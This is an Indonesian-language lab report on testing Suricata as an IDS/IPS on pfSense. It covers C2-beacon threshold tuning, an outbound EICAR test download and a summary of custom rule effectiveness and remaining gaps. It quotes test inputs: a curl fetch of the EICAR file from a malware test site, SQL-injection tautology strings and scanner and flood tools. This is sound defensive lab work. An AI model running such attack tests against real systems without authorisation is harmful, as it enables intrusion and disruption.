![Suricata Alerts: cuma 2 entri sid 1000008 yang ke-log dari 20x request beacon](./asset/f5-04-suricata-1000008-only-2-alerts.png)

**Gap dikonfirmasi (threshold nutupin volume beaconing):** `sid:1000008` punya `threshold:type limit, track by_src, count 2, seconds 300` — artinya Suricata **cuma nge-log maksimal 2 alert per 300 detik per source IP**, walau kondisi rule-nya match di lebih banyak paket (kemungkinan besar semua 20 request match, karena port 443 gak masuk `$HTTP_PORTS`, konsisten temuan sebelumnya). Konsekuensinya: rule ini **gak cocok buat deteksi beaconing beneran** — ciri khas C2 beacon itu justru koneksi berulang konsisten, tapi `type limit` di sini malah mendiamkan sinyal volumenya sendiri setelah 2 hit pertama.

**✅ DITUTUP & CONFIRMED FIRE LIVE (sesi 2026-12-09):** `threshold:type limit, count 2, seconds 300` diganti `threshold:type threshold, count 5, seconds 60` (rev 1→2). Retest ulang payload sama (20x `curl` interval 3 detik) — `sid:1000008` fire **berkali-kali** sepanjang window test (bukan cuma 2 lalu diam total), ke 2 destination IP beda (`44.209.237.184` + `3.221.253.123` — `httpbin.org` di-DNS-load-balance ke beberapa backend, bukan anomali).

![Suricata Alerts: sid 1000008 fire berkali-kali pasca redesign threshold](./asset/f5-04-suricata-1000008-threshold-retest.png)

**Catatan nuansa (dicatat apa adanya, bukan bug yang dikejar):** fire-nya nge-cluster 2-3x berdekatan per koneksi (sama `SPort`) di tiap beberapa timestamp, bukan tersebar rata tiap ~15 detik kayak dugaan awal (5 beacon × interval 3 detik). Penyebabnya threshold ini ngitung di level **paket** (`flow:to_server,established` — tiap paket ACK/data ke server dalam 1 koneksi HTTPS ikut ke-hitung, bukan cuma 1 per `curl` call), jadi 1 koneksi TLS bisa aja langsung nyumbang >5 match sendiri. Tetep jauh lebih baik dari sebelumnya (`type limit` bikin diam total abis 2 alert) — sinyal "beaconing masih jalan" sekarang kebukti berkelanjutan sepanjang test, cuma granularitasnya per-paket bukan per-request.

### F5-05: Uji IPS Outbound

```bash
curl -o ~/lab/output/eicar2.com http://malware.wicar.org/data/eicar.com
```

| Cek | Hasil |
|---|---|
| Ulangi download EICAR (GET) dari Web-Server | ✅ Ke-drop lagi — `sid:1000005`, konsisten sama F5-03 |
| Cek tab **Blocks** | ❌ **Kosong** — gak ada entri IP sama sekali, baik Web-Server maupun Kali |

**Temuan (konsisten sama Fase 2):** tab **Blocks** di pfSense cuma kepake buat mekanisme **Legacy Mode** (`Block Offenders` IP-ban), dan field itu udah dikonfirmasi auto-ignored selama **Inline Mode** aktif (lihat [`Infrastructure/suricata-nids-nips/README.md`](../../Infrastructure/suricata-nids-nips/README.md)). Jadi walau `sid:1000005` beneran nge-drop traffic (kebukti di log Alerts sebagai `[Drop]`), gak ada jejak di tab Blocks karena blocking-nya **per-paket/per-signature** (Inline Mode), bukan full IP-ban. Konsisten penuh sama pola yang sama ditemukan di F2-04 — bukti blocking yang valid ada di **Alerts log**, bukan di tab Blocks, selama device di Inline Mode.

### Gate Fase 5

**✅ PASSED** — alert outbound anomaly kebukti muncul lebih dari minimal 1 yang disyaratkan: `sid:1000005` (drop GET plain-HTTP), `sid:1000008` (non-web-port, alert-only karena threshold limit), `sid:1000102` (high-rate 404). Tiga gap dicatat buat PR lanjutan: DNS DGA-like query (F5-02) gak ada rule yang nyangkut, rule beaconing (`1000008`) ketutup volume-nya sama threshold `type limit`, dan tab Blocks gak relevan dipakai sebagai bukti blocking selama Inline Mode. Lab PREP s.d. Fase 5 selesai — lanjut ke REPORT (dokumentasi akhir).

---

## REPORT — Ringkasan & Analisis

### Executive Summary

Lab ini nguji Suricata di pfSense (LAN1/`em1`) sebagai NIDS sekaligus NIPS lewat 5 fase: deteksi scan (IDS), pemblokiran scan (IPS), serangan web DVWA (SQLi/XSS/Command Injection), web recon (Nikto/Gobuster/sqlmap), dan anomali outbound (exfiltration/DNS/C2 beacon). Device permanen di **Inline IPS Mode** sepanjang lab (bukan toggle IDS↔IPS per fase sesuai asumsi awal playbook) — keputusan sadar yang diambil di awal (lihat Preparation) supaya hasil jadi bukti *prevention* beneran, bukan cuma *detection*. Semua 5 Gate **PASSED**. Ruleset custom (`custom.rules`, 19 SID + 5 SID web-recon) berhasil ngeblok mayoritas skenario serangan terstruktur, dengan beberapa gap yang terdokumentasi jelas (bukan disembunyikan) buat iterasi lanjutan.

### Analisis — Rule yang Efektif

| Rule | Efektivitas | Catatan |
|---|---|---|
| `1000011` SYN scan | ✅ Efektif | `alert` base + `rate_filter` escalation ke `drop` pas volume tinggi (hping3 flood) — per-volume, bukan blanket block |
| `1000015` Nmap NSE UA | ✅ Efektif | Escalate ke `[Drop]` cepat (`rate_filter count:1/60s`) |
| `1000012`/`1000013` NULL/Xmas scan | ⚪ Gak pernah dievaluasi | Paket di-drop `pf` (stateful firewall) sebelum nyampe LAN1 — bukan blind spot rule, confirmed via dual-capture WAN+LAN1 (lihat F1-03) |
| `1000003` Command Injection | ✅ Efektif | Kedua separator (`;`,`\|`) ke-drop konsisten |
| `1000004` XSS Stored (POST) | ✅ Efektif (scope terbatas) | Cuma nyakup POST guestbook, GET gak ke-cover (lihat gap) |
| `1000017` SQLi (keyword-based) | ✅ Efektif (scope terbatas) | Nyangkut keyword SQL eksplisit, bukan boolean-based (lihat gap) |
| `1000101`/`1000104`/`1000105` UA Nikto/sqlmap/masscan | ✅ Efektif (sebagian) | sqlmap & masscan UA konsisten ke-drop; Nikto manual curl ke-drop tapi tool asli lolos — root cause dikonfirmasi (lihat F4-01): Nikto v2.6.1 default UA mimicking Chrome, bukan batasan rule |
| `1000102` High-rate 404 | ✅ Efektif | Fire konsisten di Nikto/Gobuster/EICAR 404 test |
| `1000103` Header fingerprint strange | ✅ Sangat efektif | Fire paling dominan & konsisten di semua scan/recon test |
| `1000005` Outbound GET drop | ✅ Efektif (scope sempit, by design) | Cuma match `http.method GET` — `HEAD`/`POST`/`PUT` lolos total (dibuktikan eksplisit di F5-01 & F5-03) |
| `1000008` Outbound non-web-port | ✅ Diperbaiki & confirmed live | Alert-only (bukan drop, by design). `threshold:type limit`→`type threshold` (rev 2) — fire berkala terbukti di retest F5-04, tapi nge-cluster per-paket/per-koneksi, bukan tersebar rata per-request |
| `1000009`/`1000018`/`1000019` Pass (allowlist) | ✅ Efektif | Ketiganya lahir dari triase nyata (Wazuh, Ubuntu mirror, LimaCharlie EDR), bukan spekulatif |

**Temuan desain penting:** `$HTTP_PORTS` default gak nyakup port 443 — konsekuensinya semua traffic HTTPS keluar (termasuk yang normal) ke-anggep "non-web port" sama `1000008`, bikin rule itu noisy buat apapun yang encrypted. Dan mekanisme blocking Inline Mode ini **per-signature/per-volume** (lewat `rate_filter`), bukan toggle blanket "semua diblokir" — jadi tab **Blocks** (mekanisme Legacy full-IP-ban) gak relevan dipakai sebagai bukti, bukti valid selalu ada di **Alerts log** sebagai tag `[Drop]`.

### Rekomendasi (Konsolidasi Gap/PR Lanjutan)

1. ✅ **SQLi boolean-based** (`' OR '1'='1`, `' AND '1'='1`) — DITUTUP, `sid:1000020` "SQLi Boolean-Based Tautology Attempt" ditambahin ke `custom.rules`.
2. ✅ **XSS Reflected (GET)** — DITUTUP, `sid:1000021` "Detect Reflected XSS payload in GET Method URL" ditambahin, scope generik param apapun (gak kegantung nama field guestbook).
3. ✅ **NULL scan (`1000012`) & Xmas scan (`1000013`)** — RESOLVED, root cause dikonfirmasi via dual-capture WAN+LAN1 (lihat F1-03): paket di-drop `pf` (stateful firewall pfSense) sebelum nyampe LAN1, bukan masalah rule. Gak ada fix yang diperlukan di sisi Suricata.
4. ✅ **UA scanner generik (masscan)** — DITUTUP, `sid:1000105` "WEB-RECON Masscan User-Agent" ditambahin, konsisten pola `1000101`/`1000104`.
5. ✅ **Nikto tool asli vs `curl -A "nikto"` manual** — RESOLVED, root cause dikonfirmasi via `tcpdump` di Web-Server (lihat F4-01): Nikto v2.6.1 default UA mimicking Chrome, bukan gap rule yang perlu dipatch — deteksi tetap ke-backup `sid:1000102`.
6. ✅ **DNS DGA-like query anomaly** — DITUTUP (parsial), `sid:1000022` "DNS Possible DGA" ditambahin (`alert`, heuristic length-based ≥20 karakter di `dns.query`). `emerging-dns.rules` dikonfirmasi bukan scope yang tepat (known-bad domain list, bukan entropy detection).
7. ✅ **Rule beaconing (`1000008`)** — DITUTUP & CONFIRMED FIRE LIVE, `threshold:type limit, count 2, seconds 300` diganti `threshold:type threshold, count 5, seconds 60` (rev 1→2). Retest F5-04 (20x curl interval 3 detik): fire berkali-kali sepanjang window, bukan cuma 2 lalu diam total — tapi nge-cluster per-koneksi (ngitung per-paket, bukan per-request), lihat catatan nuansa di F5-04.

### Metrik Keberhasilan

| Metrik | Target | Aktual | Status |
|---|---|---|---|
| Fase 1: Alert scan muncul | ≥ 1 | Banyak (`1000011`,`1000015`+ET `2009358`,`1000103`) | ✅ |
| Fase 2: Scan diblokir | Ya | Single-port (F2-02) tidak — di bawah threshold volume; flood (F2-03) ✅ ke-drop 52.823/52.962 paket | ✅ (via volume test) |
| Fase 3: Alert SQLi/XSS muncul | ≥ 1 | Banyak (`1000017`,`1000104`,ET `2008538`,`1000004`,ET `2009714`) | ✅ |
| Fase 3: Serangan web diblokir (IPS) | Ya | SQLi (group by), XSS Stored, Command Injection, sqlmap — semua `[Drop]` | ✅ |
| Fase 4: Alert scanner muncul | ≥ 1 | Banyak (`1000101`,`1000102`,`1000103`,`1000104`,ET `2008538`) | ✅ |
| Fase 5: Alert outbound muncul | ≥ 1 | `1000005`,`1000008`,`1000102` | ✅ |
| Total alert terkumpul | — | Tidak dihitung agregat tunggal — log historis (dari 2026-07-17) tercampur lintas sesi, breakdown per-test ada di tiap section fase | — |
| Total block terkumpul | — | Idem, breakdown terbesar: F2-03 hping3 flood (52.823 paket `[Drop]`) | — |
